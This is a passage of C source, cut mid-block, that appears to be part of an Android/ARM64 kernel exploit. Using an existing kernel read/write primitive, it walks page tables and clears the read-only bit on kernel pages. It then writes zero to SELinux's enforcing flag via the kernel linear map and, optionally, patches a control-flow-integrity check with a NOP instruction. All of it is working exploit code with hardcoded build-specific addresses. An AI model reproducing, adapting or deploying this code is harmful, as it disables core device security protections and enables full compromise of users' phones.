        if (getenv("KS_PERM")) {
          uint64_t g1 = 0;
          br_bid_k(0xffffff8009d018b0ULL + g_sel_slide, 4, &g1);
          uint64_t va = 0xffffff8009d02af8ULL + g_sel_slide;
          uint64_t pte_i = 0, pte_l = 0;
          uint64_t pa_i = pgwalk_pte(va, g1, &pte_i);
          printf("FINM perm va=%#llx pa_i=%#llx pte_i=%#llx g1=%#llx\n", (unsigned long long)va, (unsigned long long)pa_i, (unsigned long long)pte_i, (unsigned long long)g1); fflush(stdout);
          if (pa_i && pte_i) {
            uint64_t ph = pte_i & 0x0000FFFFFFFFF000ULL;
            uint64_t linva = ph + 0xffffffc000000000ULL - g1;
            uint64_t pa_l = pgwalk_pte(linva, g1, &pte_l);
            printf("FINM perm linva=%#llx pa_l=%#llx pte_l=%#llx\n", (unsigned long long)linva, (unsigned long long)pa_l, (unsigned long long)pte_l); fflush(stdout);
            if (pa_l && pte_l) {
              uint64_t n1 = pte_i & ~(1ULL << 7), n2 = pte_l & ~(1ULL << 7);
              int w1 = br_kwrite(pa_i, &n1, 8), w2 = br_kwrite(pa_l, &n2, 8);
              printf("FINM perm pte un-ro w1=%d w2=%d\n", w1, w2); fflush(stdout);
              uint32_t z = 0;
              int w3 = br_kwrite(linva + (va & 0xFFF), &z, 4);
              printf("FINM perm write enforcing=0 via lin -> %d\n", w3); fflush(stdout);
              { int ef = open("/sys/fs/selinux/enforce", O_RDONLY); char b[8] = {0};
                if (ef >= 0) { ssize_t r = read(ef, b, 7); (void)r; close(ef); }
                printf("FINM perm enforce now='%s'\n", b); fflush(stdout); }
              if (getenv("KS_CFIPATCH")) {
                uint64_t pva = 0xffffff80081f8888ULL + g_sel_slide;
                uint64_t pte_c = 0, pte_c2 = 0;
                uint64_t pa_c = pgwalk_pte(pva, g1, &pte_c);
                if (pa_c && pte_c) {
                  uint64_t phc = pte_c & 0x0000FFFFFFFFF000ULL;
                  uint64_t linc = phc + 0xffffffc000000000ULL - g1;
                  uint64_t pa_c2 = pgwalk_pte(linc, g1, &pte_c2);
                  printf("FINM cfipatch pva=%#llx pa=%#llx pte=%#llx linc=%#llx pa2=%#llx pte2=%#llx\n", (unsigned long long)pva, (unsigned long long)pa_c, (unsigned long long)pte_c, (unsigned long long)linc, (unsigned long long)pa_c2, (unsigned long long)pte_c2); fflush(stdout);
                  if (pa_c2 && pte_c2) {
                    uint64_t nn1 = pte_c & ~(1ULL << 7), nn2 = pte_c2 & ~(1ULL << 7);
                    int q1 = br_kwrite(pa_c, &nn1, 8), q2 = br_kwrite(pa_c2, &nn2, 8);
                    printf("FINM cfipatch pte wr q1=%d q2=%d\n", q1, q2); fflush(stdout);
                    uint32_t nop = 0xd503201f;
                    int wp = br_kwrite(linc + (pva & 0xFFF), &nop, 4);
                    printf("FINM cfipatch wrote nop -> %d\n", wp); fflush(stdout);
                  }
